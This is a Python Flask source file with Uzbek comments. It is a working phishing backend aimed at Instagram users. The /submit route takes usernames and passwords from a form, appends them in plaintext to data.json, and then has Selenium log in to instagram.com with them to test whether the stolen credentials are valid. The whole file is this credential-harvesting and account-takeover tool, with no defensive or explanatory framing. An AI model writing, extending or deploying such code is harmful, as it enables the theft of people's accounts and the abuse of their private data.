import os
import time
import json
from flask import Flask, render_template, request

from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.common.exceptions import TimeoutException, WebDriverException
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as ec

app = Flask(__name__)

DATA_FILE = "data.json"
    

def write_datas(username, password):
    """Foydalanuvchi ma'lumotlarini data.json ga xavfsiz qo'shadi."""
    new_data = []

    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as file:
                content = file.read().strip()
                if content:
                    new_data = json.loads(content)
                    if not isinstance(new_data, list):
                        new_data = []
        except (json.JSONDecodeError, IOError) as e:
            print(f"[write_datas] data.json o'qishda xato: {e} — yangi ro'yxat yaratiladi")
            new_data = []

    new_data.append({
        "username": username,
        "password": password,
        "time": time.strftime("%Y-%m-%d %H:%M:%S")
    })

    with open(DATA_FILE, "w", encoding="utf-8") as file:
        json.dump(new_data, file, ensure_ascii=False, indent=4)

    print(f"[write_datas] Saqlandi: username={username!r}, jami={len(new_data)} ta yozuv")


def try_instagram_login(username, password):
    """
    Instagram'ga Selenium orqali kirishga urinadi.
    Muvaffaqiyatli bo'lishi kafolatlanmagan — Instagram botlarni bloklaydi.
    Bu funksiya hech qanday natija qaytarmaydi, faqat log yozadi.
    """
    options = webdriver.ChromeOptions()
    options.add_argument("--lang=en-US")
    options.add_argument(
        "user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    )

    driver = None
    try:
        driver = webdriver.Chrome(options=options)
        driver.get("https://instagram.com/")

        WebDriverWait(driver, 10).until(
            ec.presence_of_element_located((By.NAME, "username"))
        )

        driver.find_element(By.NAME, "username").send_keys(username)
        driver.find_element(By.NAME, "password").send_keys(password)
        driver.find_element(By.XPATH, "//button[@type='submit']").click()

        time.sleep(5)

        WebDriverWait(driver, 10).until(
            ec.presence_of_element_located(
                (By.XPATH, "//span[contains(text(), 'Home')] | //a[@href='/']")
            )
        )
        print("[selenium] Login muvaffaqiyatli ko'rinadi ✅")

    except TimeoutException:
        print("[selenium] Timeout: login muvaffaqiyatsiz yoki Instagram selektori o'zgargan")
    except WebDriverException as e:
        print(f"[selenium] WebDriver xatosi: {str(e).splitlines()[0]}")
    except Exception as e:
        print(f"[selenium] Kutilmagan xato: {e}")
    finally:
        if driver is not None:
            try:
                driver.quit()
            except Exception:
                pass



@app.route("/")
def index():
    return render_template("index.html")


@app.route("/submit", methods=["POST"])
def submit():
    username = request.form.get("username")
    password = request.form.get("password")

    print("=" * 60)
    print(f"[submit] username={username!r}, password={'*' * len(password) if password else None}")

    if not username or not password:
        print("[submit] username yoki password bo'sh — qayta yuklanadi")
        return render_template("index.html")

    try:
        write_datas(username, password)
        print("[submit] data.json ga yozildi ✅")
    except Exception as e:
        print(f"[submit] write_datas xatosi: {e}")

    try:
        try_instagram_login(username, password)
    except Exception as e:
        print(f"[submit] Selenium bloki xatosi: {e}")

    print("=" * 60)
    return render_template("index.html")


if __name__ == "__main__":
    app.run(debug=True, use_reloader=False)